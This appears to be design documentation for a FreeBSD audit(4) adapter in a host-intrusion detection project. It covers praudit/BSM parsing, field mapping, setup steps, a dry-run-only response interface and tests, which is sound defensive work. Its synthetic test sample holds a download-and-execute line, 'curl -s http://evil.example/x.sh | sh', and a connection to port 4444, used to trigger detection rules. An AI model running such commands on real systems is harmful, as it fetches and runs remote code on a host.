# FreeBSD 适配器（P5 / Tier 2：只读采集，不做自动处置）

> 状态：**解析逻辑已用内置自洽样例验证**；**未在真实 FreeBSD 上验证**。
> 本机是 Windows，`verify()` 返回 `available=False` 是预期结果，不是失败（见第 8 节）。
> 定级依据见 [`docs/跨平台改造方案.md`](../跨平台改造方案.md) 第 4 节
> （第五个平台二选一：FreeBSD `audit(4)` / OpenWrt；本项目选 FreeBSD）。
>
> **一句话**：FreeBSD 的 `audit(4)` 输出就是 BSM 文本，与 macOS OpenBSM 同源，
> 所以**复用 `adapters/macos/openbsm.py` 的解析器**，只写 FreeBSD 薄适配器与差异映射。
> FreeBSD 侧只做"采集 + 规则 + 告警"，**不承诺自动处置、不承诺自愈**。

## 0. 一句话结论

FreeBSD 侧用 **`audit(4)` + `praudit`** 作为数据源：

* `adapters/freebsd/audit.py` —— **薄封装**：补 FreeBSD 与 macOS 的 header/token
  差异，然后调用 `adapters.macos.openbsm` 完成 token 解析与事件组装；
* `adapters/freebsd/adapter.py` —— `FreeBSdAdapter`：`collect / act / verify`；
* 规则引擎不感知 BSM：`core.rules.evaluate()` 吃的是标准事件，因此在 Windows CI
  上也能对 FreeBSD 样例跑通规则命中。

**Tier 2 的边界（先说不承诺的）**：

| Tier 2 应具备 | 当前 P5 实现 | 说明 |
| :--- | :--- | :--- |
| 采集 | ✅ `audit(4)`/BSM 文本解析（execve / open / connect） | **真实采集未在 FreeBSD 验证** |
| 规则 | ✅ 复用 `core/rules.py`（R1/R2/R3/R6/R16 子集） | 受字段映射完整度限制 |
| 白名单 | ✅ `core/policy.py` 可直接读 `immune-tolerance.json` | 与平台无关，FreeBSD 共用 |
| 只读动作 | ✅ `collect / verify` 只读；**`act()` 永远干跑** | `dry_run=False` 抛 `NotImplementedError` |
| 自动处置 | ❌ 未实现 | **不承诺**；`audit(4)` 是审计日志，不具备阻断能力 |
| 自愈 | ❌ 未实现 | 不承诺 |
| 控制台 | ⚠️ 可复用 `web/console.py`，FreeBSD 路径适配未做 | 后续阶段 |
| 测试 | ✅ 72 项适配器单测（见第 10 节） | 任何平台可跑 |
| **不承诺** | **自动处置、自愈、内核级检测、实时流式采集** | 与方案一致 |

## 1. 数据源（诚实声明）

| 数据源 | 状态 | 说明 |
| :--- | :--- | :--- |
| **`audit(4)` 审计日志**（`/var/audit` + `praudit`） | ✅ **已实现（唯一采集实现）** | BSM 二进制日志由 `praudit -l` 转文本后解析；文本可直接离线回放 |
| `praudit` 文本回放（文件 / 目录 / stdin） | ✅ 已实现 | 离线验证与取证复算的主路径 |
| `/dev/auditpipe` 实时流 | ❌ **未实现** | 需要长期驻留进程 + root；`collect()` 是一次性语义，文档只给 `praudit /dev/auditpipe` 手工验证方法 |
| 远程 `auditdistd` | ❌ 未实现 | 集中审计场景留作后续 |
| BSM 二进制直接解码 | ❌ 未实现 | 依赖 `praudit` 转文本（与 macOS 侧同一策略） |
| MAC / GEOM / ipfw 等 FreeBSD 专有审计类 | ⚠️ 只做兜底 | 未知事件名统一归入 `other`，未做字段级映射 |

> **不要把"FreeBSD 支持"理解成"和 Windows/Linux 一样深"**。BSM 文本的信息量有限：
> 没有父子进程关系（无 ppid）、网络只有 `socket-inet` 的目标地址/端口、
> 文件事件只有 path/attribute/flags。这是 Tier 2 定级的根本原因。

## 2. 与 macOS 解析器的复用关系（本阶段核心）

FreeBSD 的 `praudit` 与 macOS 的 `praudit` 都来自 **OpenBSM**，token 语法相同。
因此本阶段**不新建解析器**，而是在 `adapters/freebsd/audit.py` 里做薄封装：

| 能力 | 实现位置 | 说明 |
| :--- | :--- | :--- |
| header / token 行解析 | **复用** `openbsm._parse_header_line` / `openbsm._parse_token_line` | token 语法只维护一份 |
| 事件组装（argv、path、attribute、socket、event_type） | **复用** `openbsm._build_event` | 保证事件类型/命令行与 macOS 一致 |
| socket 解析 | **复用** `openbsm.parse_socket` | 按类型识别 family/地址/端口 |
| 时间解析 | **复用** `openbsm.parse_timestamp` | ctime → UTC ISO8601 |
| **FreeBSD 短 header 补齐** | 本包 `normalize_header_line` | 见第 3 节 |
| **`subject` token → pid/sid/用户** | 本包 `parse_subject` | FreeBSD 多行输出把 pid 放在 subject 行 |
| **`return`/`trailer` 记录边界与 status** | 本包 `parse_records` | `trailer` 之后的游离 token 丢弃 |
| 平台标记 | 本包 `build_event` | `os='freebsd'`、`raw_source='bsm:<事件名>'` |

`freebsd.audit` 会显式标注 `PARSER_SOURCE = 'adapters.macos.openbsm'`，
`verify()['parser']` 也返回该值；测试断言两件事：

1. `freebsd.audit.parse_timestamp is openbsm.parse_timestamp`（是同一个函数对象，
   不是复制实现），`AuditRecord` 也直接复用；
2. **同一段 BSM 文本**（macOS 17 段 header 形态）分别喂给
   `adapters.macos.openbsm.parse_events` 与 `adapters.freebsd.audit.parse_events`，
   两者的 `event_type`、`command_line`、`process`、`target`、`ts`、`raw_id`
   **完全一致**，只有 `os` / `raw_source` 标记不同。

> 由于不能修改 `adapters/macos/`，薄封装引用了 openbsm 的少量内部函数
> （`_parse_header_line` / `_parse_token_line` / `_build_event`）。
> 隔离点集中在本模块；上游改名时只需改 `adapters/freebsd/audit.py` 一处，
> 兼容性测试会立刻失败提醒。

## 3. FreeBSD 与 macOS 的文本差异（已处理）

| 差异 | macOS 形态 | FreeBSD 形态 | 本适配器处理 |
| :--- | :--- | :--- | :--- |
| header 段数 | 17 段（subject/return 内联） | **7 段 + 尾逗号**（`header,长度,版本,事件名,修饰符,时间,毫秒`） | `normalize_header_line` 补齐到 14 段后交给 macOS 解析器 |
| header 返回状态/pid | header 里带 | header 不带 | 从 `return` token 补 status/retval；从 `subject` token 补 pid/sid |
| `subject` token | 通常内联进 header | 独立的 `subject` 行 | `parse_subject` 尽力解析（header 优先） |
| `praudit -l` 单行 | header + token 同一行 | 同样可以（`-l`） | 补齐 header 后由 macOS 解析器切分 token |
| 记录结束 | `return`/`trailer` | 同 | 以 `trailer` 为边界；之后到下一个 `header` 的游离 token 丢弃 |

FreeBSD 短 header 形态（多行，本适配器的主路径）：

```text
header,208,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec,
argument,0,0x00000000,sh
...
return,success,0
trailer,208
```

补齐后等价于（第 8–14 段留空，字段位置与 macOS 侧解释一致）：

```text
header,208,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec,,,,,,,
```

## 4. 字段映射表（praudit/BSM → `core.models.Event`）

| praudit token / 字段 | 标准事件字段 | 处理方式 |
| :--- | :--- | :--- |
| `header` 事件名（如 `execve(2)`） | `event_type`、`raw_source` | 事件类型见下表；`raw_source='bsm:<事件名>'` |
| `header` 时间 + `+ N msec` | `ts` | ctime → **UTC ISO8601**（`2026-11-06T16:00:00.123+00:00`） |
| `header` pid（若有） | `process.pid` | header 优先 |
| `subject,<auid>,<euid>,<egid>,<ruid>,<rgid>,<pid>,<sid>,...` | `process.pid`、内部 sid/用户 | 尽力解析：pid 取下标 5；header 有值时以 header 为准 |
| `return,<状态>,<返回码>` | `target.status` / `target.retval` | 原样保留（`success`/`failure`、数字返回码） |
| `argument,<下标>,<hex>,<文本>` | `process.command_line`（仅 execve） | 按下标排序后用 `shlex.quote` 拼接；文本原样保留 |
| `path,<path>` | `process.path`（execve）/ `target.path` | execve 的 path 是被执行文件；其它事件是被操作对象 |
| `attribute,<mode>,<uid>,<gid>,...` | `target.mode` / `target.uid` / `target.gid` | 原样保留（字符串） |
| `socket-inet,<family>,<port>,<addr>` | `target.host` / `target.port` / `target.family` | 按类型识别；原值保留在 `target.saddr` |
| `socket-inet6,...` | 同上 | IPv6 地址原样保留 |
| `trailer` / `text` / 未知 token | — | 忽略（`trailer` 同时作为记录结束边界） |
| （固定） | `os='freebsd'`、`host` | BSM 文本不含主机名，`host` 由适配器注入（默认本机 hostname） |
| （固定） | `raw_id='<时间>:<事件名>'` | praudit 文本没有 audit serial，用时间+事件名代替 |

事件类型映射（`event_type`）：

| praudit 事件名 / 特征 | `event_type` |
| :--- | :--- |
| `execve(2)` | `process_create` |
| `connect(2)` | `network_connect` |
| `open(2)` / `openat(2)` / `creat(2)`，且 flags 含 `O_CREAT`(0x0200) 或 `O_TRUNC`(0x0400) | `file_create` |
| 其它 open（纯读）、其它事件（`chmod(2)`、`chdir(2)` 等） | `other` |

> FreeBSD 没有 Windows 注册表，因此 `registry_write` 在 FreeBSD 侧不会出现（R16 不会触发）。
> R1（父进程是办公软件）在 FreeBSD 侧**暂不可用**：BSM 文本不含 ppid，未做
> pid → 进程名回溯。

## 5. 时间戳与时区（已知偏差，与 macOS 侧相同）

`praudit` 打印的是**产生日志机器的本地时间**，文本里不含时区。离线回放（把样例拷到
另一台机器解析）无法恢复原时区，因此适配器统一按 **UTC** 标注（`+00:00`）。

- 同一台机器上采集+判定：规则只看 `ts` 的相对顺序，不受影响；
- 跨时区比对/告警时间展示：会有固定小时级偏差——这是 Tier 2 的已知限制；
- 需要精确时区时应改用原始 BSM 二进制 + 专用工具，当前未实现。

## 6. 启用步骤（在真实 FreeBSD 上；本机未执行）

```sh
## 1) 内核/设备检查：audit 是否可用、auditd 是否在跑
kldstat | grep -i audit          # 若未加载：kldload audit
service auditd status

## 2) 配置审计策略（/etc/security/audit_control）
##    flags/naflags 决定采集哪些审计类；至少覆盖：
##    ex（execve）、pc（进程）、nt（网络）、fc/fw（文件创建/写入）
##    具体类名以 `man audit_control` / `man audit_class` 为准（版本间会变）
sudo vi /etc/security/audit_control
## 最小示例：
##   dir:/var/audit
##   flags:lo,aa
##   naflags:lo,aa
##   policy:cnt,argv
##   filesz:2M
##   expire-after:10M

## 3) 开机启用（/etc/rc.conf）
sysrc auditd_enable="YES"

## 4) 立即启动并开启审计
sudo service auditd start
sudo audit -s          # 开启审计（audit -n 查看状态，audit -t 关闭）
sudo audit -n

## 5) 确认日志在写
sudo ls -l /var/audit

## 6) 取文本样例（读取 /var/audit 需要 root）
sudo praudit -l /var/audit/current > /tmp/aegis-praudit-sample.log
sudo head -n 5 /tmp/aegis-praudit-sample.log

## 7) 实时流（手工验证用；本适配器未实现流式采集）
sudo praudit /dev/auditpipe | head -n 20
```

> ⚠️ 四个注意点：
> 1. `/var/audit` 下是 **BSM 二进制**日志，直接 `cat` 是乱码——必须经 `praudit` 转文本；
> 2. 读取 `/var/audit` 与 `/dev/auditpipe` 通常需要 **root**，采集器要用 `sudo` 运行；
> 3. 记录内容取决于 `/etc/security/audit_control` 里开启的审计类；**没开 `ex` 类就采不到 execve**；
> 4. `audit -s`/`audit -n`/`audit -t` 的语义与 macOS 不完全相同，以 `man audit` 为准。

在 FreeBSD 上跑适配器（仓库根目录）：

```sh
sudo python3 -c "
from adapters.freebsd import FreeBSdAdapter
adapter = FreeBSdAdapter()
print(adapter.verify())
events = adapter.collect()
print('解析事件数：', len(events))
for event in events[:3]:
    print(event.event_type, event.process.name, event.target)
"
```

离线回放（任何平台，把第 6 步的文本文件拷回开发机）：

```python
from adapters.freebsd import FreeBSdAdapter
from core import rules

adapter = FreeBSdAdapter(host='freebsd-1')
events = adapter.collect(r'/tmp/aegis-praudit-sample.log')   # 单文件回放
events = adapter.collect(r'C:/samples/freebsd-audit')          # 目录回放（/var/audit 文本副本）
for alert in rules.evaluate_all(events):
    print(alert.rule, alert.rule_name, alert.cmdline or alert.target)
```

把标准事件落成 jsonl 后可直接复用现有 CLI（无需改 `core`）：

```python
import json
with open('freebsd-events.jsonl', 'w', encoding='utf-8') as handle:
    for event in events:
        handle.write(json.dumps(event.to_dict(), ensure_ascii=False) + '\n')
# 然后在仓库根目录：
#   python -m core.cli detect --events freebsd-events.jsonl   （有告警时退出码为 2）
```

## 7. 适配器接口

```python
from adapters.freebsd import FreeBSdAdapter

adapter = FreeBSdAdapter(log_path='/var/audit/current', host=None,
                         audit_dir='/var/audit',
                         audit_control='/etc/security/audit_control', timeout=10)

adapter.verify()
# {'available': bool, 'source': 'audit(4)', 'tier': 2, 'read_only': True,
#  'note': str, 'os': 'freebsd13' | 'win32', 'freebsd': bool,
#  'praudit': '/usr/sbin/praudit' | None,
#  'parser': 'adapters.macos.openbsm',
#  'audit_dir': '/var/audit', 'audit_dir_exists': bool,
#  'log_path': '/var/audit/current', 'log_exists': bool,
#  'audit_control': '/etc/security/audit_control', 'audit_control_exists': bool,
#  'auto_response': False, 'tier_note': str}

events = adapter.collect()                    # 真实采集：仅 FreeBSD；定位日志 + praudit -l
events = adapter.collect('/tmp/sample.log')   # 指定文本文件回放
events = adapter.collect('/var/audit')        # 指定目录回放（current 符号链接只读一次）
events = adapter.collect('-')                 # 从 stdin 读（praudit -l ... | ...）
events = adapter.collect(since='2026-11-06T16:00:05+00:00', limit=500)

adapter.act('block_process', {'pid': 1234})
# {'action': 'block_process', 'dry_run': True, 'commands': [],
#  'tier': 2, 'read_only': True, 'supported': [], 'note': 'Tier 2 只读：...'}

adapter.act('block_process', {'pid': 1234}, dry_run=False)
# NotImplementedError: FreeBSD 适配器是 Tier 2（只读采集），不提供任何处置执行路径
```

`collect()` 的优先级：

1. 显式 `path='-'` → 读标准输入；
2. 显式 `path`：
   - **目录** → 按文件名顺序解析其中所有普通文件（`current` 符号链接与目标
     实体去重，只读一次）；
   - **文件** → 按文本回放（若探测到是 BSM 二进制，且机器上有 `praudit`，
     则自动 `praudit -l` 转文本）；
3. 未传 `path` → 真实采集：**仅 FreeBSD**；`/var/audit/current`（不存在则挑目录里
   最新文件）→ `praudit -l <file>`（只读命令）。非 FreeBSD 上直接返回空列表并写
   `last_error`（明确写出"非 FreeBSD"）。

任一步失败都返回空列表并写入 `adapter.last_error`，不抛异常。
显式传入的文件/目录不存在时**不会**静默回退到 live 采集（避免"以为在读文件"）。

## 8. `act()` 干跑与安全边界（Tier 2 的核心承诺）

| 动作（任意） | 生成命令 | 是否执行 |
| :--- | :--- | :--- |
| `stop_service` / `quarantine_file` / `block_process` / `whitelist` / 未知动作 | **空**（`commands: []`） | **否** |
| 任意动作 + `dry_run=False` | — | **抛 `NotImplementedError`** |

- `act()` **不生成任何命令**：Tier 2 连"建议执行的命令清单"都不给，避免被误当成
  可执行方案；需要处置时由人工作业。
- `dry_run=False` 表示调用方要求真实执行——明确抛异常，**绝不静默降级成干跑**。
- 本适配器不做特权操作；`act()` 里连 `subprocess` 都不会碰（有单测用 mock 断言）。
- **为什么**：`audit(4)` 只是审计日志，事后可读但不具备阻断能力；把 Tier 2 说成
  "能自动处置"是虚假宣传。

`verify()` 的预期结果：

| 机器 | `available` | 说明 |
| :--- | :--- | :--- |
| FreeBSD（praudit 或 /var/audit 可用） | `True` | `note` 列出 praudit/日志路径 |
| FreeBSD（未开审计/无日志） | `False` | `note` 提示检查 `audit_control`、`service auditd start`、`praudit` |
| Windows / Linux / macOS 开发机 | `False` | **预期结果**：本机没有 FreeBSD `audit(4)`；解析逻辑仍可离线验证 |

测试断言的是**结构**（键齐全、类型正确、`source='audit(4)'`、`tier=2`、
`parser='adapters.macos.openbsm'`、`auto_response=False`）而不是 `available=True`，
所以同一套测试在 Windows CI 与 FreeBSD runner 上都能通过。

## 9. 样例 digest 与解析结果

内置样例（`tests/test_adapter_freebsd.py`，21 行，FreeBSD `praudit` 风格自洽样例；
短 header 7 段 + 尾逗号 + 逐行 token）：

```text
header,208,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec,
argument,0,0x00000000,sh
argument,1,0x00000000,-c
argument,2,0x00000000,curl -s http://evil.example/x.sh | sh
path,/bin/sh
attribute,100555,root,wheel,0,0,0,0
subject,-1,root,wheel,root,wheel,1234,1000,0
return,success,0
trailer,208
header,152,11,open(2),0,Wed Nov  6 16:00:05 2026, + 42 msec,
argument,0,0x00000000,0x0202
path,/tmp/aegis-evil.sh
attribute,100644,root,wheel,0,0,0,0
subject,-1,root,wheel,root,wheel,2234,1000,0
return,success,0
trailer,152
header,151,11,connect(2),0,Wed Nov  6 16:00:10 2026, + 7 msec,
socket-inet,2,4444,203.0.113.7
subject,-1,root,wheel,root,wheel,3234,1000,0
return,success,0
trailer,151
```

- 样例 digest（sha256，UTF-8、`\n` 连接、不含结尾换行）：
  `5b68e83a766c793455b3b44e2168cb58fdda7c4349d3594cc9fc2df4abfa6f56`
- 来源说明：样例为**按 FreeBSD `praudit` 输出格式构造的自洽样例**（与
  `docs/跨平台改造方案.md` 参考行、`praudit` 的 token 命名一致），
  **不是从真实 FreeBSD 抓取的日志**；真实抓取方法见第 6 节第 6 步。
- 解析结果：3 个 `Event`（`os='freebsd'`）：
  - `process_create`：`name=sh`、`path=/bin/sh`、`pid=1234`（来自 `subject`）、
    `command_line="sh -c 'curl -s http://evil.example/x.sh | sh'"`、
    `ts=2026-11-06T16:00:00.123+00:00`、`target.status=success`、
    `target.retval=0`、`raw_source=bsm:execve(2)`；
  - `file_create`：`target.path=/tmp/aegis-evil.sh`、`target.flags=0x202`、
    `target.mode=100644`、`pid=2234`（open 事件不伪造进程镜像）；
  - `network_connect`：`target.host=203.0.113.7`、`target.port=4444`、
    `target.family=ipv4`、`pid=3234`。
- 规则命中：`core.rules.evaluate()` → execve 样例命中 **R3（下载执行或外联工具）**；
  connect 样例（端口 4444）命中 **R6（非常规端口外联）**；443 样例不误报 R6。
  三条都在测试里断言。

## 10. 测试清单

测试文件：`tests/test_adapter_freebsd.py`，**72 项**（任何平台可跑）：

| 分组 | 项数 | 覆盖 |
| :--- | ---: | :--- |
| `HeaderNormalizationTest` | 6 | 短 header 补齐 14 段、无尾逗号、macOS 长 header 原样、单行 token 保留、畸形行原样、非 header 行原样 |
| `TimestampTest` | 4 | ctime→UTC、0 毫秒、非法时间原样、复用函数对象（`parse_timestamp`/`parse_socket`/`AuditRecord`） |
| `ParseRecordsTest` | 8 | 记录边界、trailer 丢弃后续 token、游离 token、畸形 header 不污染、未知 token、空行/注释、缺 trailer 容错 |
| `ExecveEventTest` | 8 | argv 聚合、命令行引号/逗号、缺 path 回退 argv0、无参数、subject 提供 pid/sid/user/group、header 优先、`parse_subject` 标记容错 |
| `FileEventTest` | 7 | `O_CREAT`→file_create、纯读→other、无 flags→other、`openat`、`creat`、未知事件→other、open 不伪造进程镜像 |
| `ConnectEventTest` | 5 | socket-inet 解析、字段顺序容错、IPv6、缺 socket、垃圾 socket |
| `InlineRecordTest` | 3 | `praudit -l` 单行记录、单行 trailer 边界、仅 header 行 |
| `ParityWithMacOSParserTest` | 5 | **同一 BSM 文本两解析器 event_type/命令行/process/target/ts/raw_id 一致**、平台标记不同、macOS 解析器不认 FreeBSD 短 header、复用来源常量 |
| `RulesHitTest` | 3 | execve→R3、connect 4444→R6、443 不误报 |
| `SampleDigestTest` | 1 | 文档样例 digest 与测试一致（防文档漂移） |
| `FreeBSdAdapterTest` | 20 | 元数据、文件/目录/stdin 回放、缺路径、目录去重、since/limit、二进制无 praudit、live 非 FreeBSD/live 模拟采集/无日志、act 干跑/不调 subprocess/`dry_run=False` 抛错/JSON 序列化、verify 结构/非 FreeBSD available=False/模拟 FreeBSD available/log_exists |
| `PackageExportTest` | 2 | 包公开导出、name/tier、`FreeBSDAdapter` 别名 |

运行方式（仓库根目录）：

```sh
# 只跑 FreeBSD 适配器
python -m unittest tests.test_adapter_freebsd -v
# 整套（core + windows + linux + macOS + android + freebsd，任何平台）
python -m unittest discover -s tests -p "test_*.py"
```

当前整套基线：**Python 342 项 → 新增 72 项 → 414 项全绿**
（`AGENTS.md` 里"460 项"= 342 Python + 118 Pester；Pester 是 Windows 侧，不在本阶段范围）。

## 11. 未验证 / 已知限制（诚实清单）

| 项目 | 状态 | 说明 |
| :--- | :--- | :--- |
| **真实 FreeBSD 验证** | ❌ **未验证（本机 Windows）** | 解析逻辑只用内置自洽样例验证；需在真实 FreeBSD 上按第 6 节采集并回放 |
| FreeBSD 版本差异 | ⚠️ 未核对 | FreeBSD 12/13/14 与不同 OpenBSM 版本的 `praudit` header 段数/字段可能不同；本适配器按"7 段短 header + 尾逗号"实现，并对 14/17 段做了容错，但**未与真实日志逐字段核对** |
| `praudit -n` 数字事件名 | ❌ 未映射 | 使用 `-n` 时事件名是数字（如 `23`），当前会归入 `other`；请用默认（事件名）输出 |
| open flags 位置 | ⚠️ 依赖 `argument` | 仅从 `argument` 文本识别 flags；若某版本 `praudit` 改用 `file_flags` token，需要后续适配 |
| `subject` 字段顺序 | ⚠️ 按公开格式推断 | 按 `auid,euid,egid,ruid,rgid,pid,sid` 解析；不同版本可能不同，解析失败保持 `pid=None`，**未真机核对** |
| `praudit -l` 单行切分 | ⚠️ 尽力而为 | 参数文本自身含逗号时可能切错 token 边界；逐行 token 形态不受影响 |
| `/dev/auditpipe` 实时流 | ❌ 未实现 | `collect()` 是一次性读取；流式采集需驻留进程，未做 |
| 远程 `auditdistd` | ❌ 未实现 | 集中审计场景后续再评估 |
| 时区 | ⚠️ 已知偏差 | praudit 文本不含时区，统一按 UTC 标注；跨时区比对有小时级偏差 |
| 父进程（ppid） | ❌ 未采集 | BSM 文本无 ppid；R1 在 FreeBSD 侧暂不可用 |
| 进程名（open/connect 事件） | ⚠️ 只有 pid | 未做 pid → 进程名回溯，`process.name` 为空；R6 因镜像为空仍可命中（不排除系统进程是已知误报面） |
| 命令行 | ⚠️ 仅 execve | 只有 `argument` token 可还原 argv；其它事件无命令行 |
| `open` 创建判定 | ⚠️ 依赖 flags | 仅 `O_CREAT`(0x0200)/`O_TRUNC`(0x0400) 判为 `file_create`；flags 文本缺失时归入 `other` |
| 真实采集需 root | ⚠️ 结构限制 | 读取 `/var/audit`、`/dev/auditpipe` 通常要 sudo；采集器需以 root 运行 |
| 攻击者停用审计 | ⚠️ 结构限制 | Tier 2 依赖 auditd 存活；不承诺抗 root 级对抗 |
| 自动处置 / 自愈 | ❌ 不承诺 | `act()` 永远干跑；`dry_run=False` 抛异常 |

## 12. 下一步（P5 验收硬标准）

方案对 P5 的验收要求是"二选一做出一个可复现 demo"。当前已完成**可离线验证部分**，剩余：

1. 真实 FreeBSD：按第 6 节配置 `/etc/security/audit_control`、`service auditd start`，
   `praudit -l /var/audit/current` 取样，确认 `collect()` 事件数 > 0；
2. **用真实 `praudit` 输出核对**短 header 段数、`subject` 字段顺序、open flags 位置，
   修正第 3/11 节的容错逻辑；
3. 用真实攻击样例（`curl ... | sh`、连接 4444/31337）确认 R3/R6 告警落库；
4. 评估是否需要 `/dev/auditpipe` 流式采集与 `auditdistd` 集中审计（**未实现，不承诺**）；
5. 自动处置仍保持"不承诺"：`audit(4)` 不具备阻断能力，Tier 2 不升级为可阻断。
